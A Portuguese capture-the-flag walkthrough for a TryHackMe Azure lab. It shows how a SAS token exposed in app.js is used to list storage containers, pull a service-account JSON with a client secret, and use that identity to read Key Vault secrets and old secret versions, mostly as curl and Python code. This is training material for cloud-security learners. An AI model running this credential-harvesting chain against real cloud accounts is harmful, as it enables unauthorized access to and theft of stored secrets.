# Dia 9 - CryptoCabana

Guia da sala [CryptoCabana](https://tryhackme.com/room/hh-cryptocabana-f81cac95). Um SAS exposto no JavaScript permite listar contêineres do Storage; um arquivo em `vault` revela uma identidade de serviço com acesso excessivo ao Azure Key Vault.

## Tarefa 1, pergunta 1 - What is the flag?

### Examinar a página pública

Marque a etapa de preparação da sala como concluída. A página do desafio está em `https://cryptocabanaf5scjagc.z13.web.core.windows.net/`. Leia `app.js` antes de inserir qualquer frase:

```bash
curl -s 'https://cryptocabanaf5scjagc.z13.web.core.windows.net/app.js' > app.js
grep -E 'STORAGE_ACCOUNT|BACKUPS_CONTAINER|BACKUP_SAS' app.js
```

O `BACKUP_SAS` foi entregue ao navegador. Ele permite **ler e listar** recursos do Storage, inclusive fora do contêiner `backups` mostrado pela aplicação. Não coloque o token em um guia ou log público.

### Listar contêineres e recuperar a identidade de serviço

Use o valor de `BACKUP_SAS` no pedido ao serviço Blob:

```text
GET https://<STORAGE_ACCOUNT>.blob.core.windows.net/<BACKUP_SAS>&comp=list
GET https://<STORAGE_ACCOUNT>.blob.core.windows.net/vault<BACKUP_SAS>&restype=container&comp=list
```

A primeira resposta inclui o contêiner `vault`; a segunda lista `backup-service-account.json` e `seed_phrase.txt`. Baixe o JSON com o mesmo SAS. Ele contém `client_id`, `client_secret`, `tenant_id` e `key_vault_uri`. Guarde essas credenciais apenas no ambiente de laboratório.

### Ler o histórico do Key Vault

Na Kali, use a API OAuth da Microsoft para obter um token da identidade de serviço:

```python
import requests

creds = requests.get('URL_DO_BLOB_JSON_COM_SAS').json()
response = requests.post(
    f"https://login.microsoftonline.com/{creds['tenant_id']}/oauth2/v2.0/token",
    data={
        'client_id': creds['client_id'],
        'client_secret': creds['client_secret'],
        'grant_type': 'client_credentials',
        'scope': 'https://vault.azure.net/.default',
    },
)
response.raise_for_status()
headers = {'Authorization': 'Bearer ' + response.json()['access_token']}
vault = creds['key_vault_uri']
items = requests.get(vault + 'secrets?api-version=7.4', headers=headers).json()
print([item['id'] for item in items['value']])
```

A lista inclui três segredos `key-shard-*` e `master-key`. A identidade não consegue obter o valor de `master-key`, mas consegue ler os fragmentos. O valor atual de `key-shard-2` é uma mensagem de rotação. Liste as versões e leia o ID da versão mais antiga:

```python
name = 'key-shard-2'
versions = requests.get(
    vault + f'secrets/{name}/versions?api-version=7.4', headers=headers
).json()['value']
for version in sorted(versions, key=lambda item: item['attributes']['created']):
    item = requests.get(version['id'] + '?api-version=7.4', headers=headers).json()
    print(version['attributes']['created'], item.get('value'))
```

No mesmo interpretador ou script Python, leia os valores atuais das outras duas partes:

```python
for name in ('key-shard-1', 'key-shard-3'):
    response = requests.get(vault + f'secrets/{name}?api-version=7.4', headers=headers)
    response.raise_for_status()
    print(name, response.json().get('value'))
```

Concatene os três fragmentos na ordem numérica, usando a versão **antiga** do segundo. O texto resultante resolve a pergunta.

Resposta: `THM{n0t...}`

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.

[Voltar ao índice Hacker Holidays 2026](README.md)
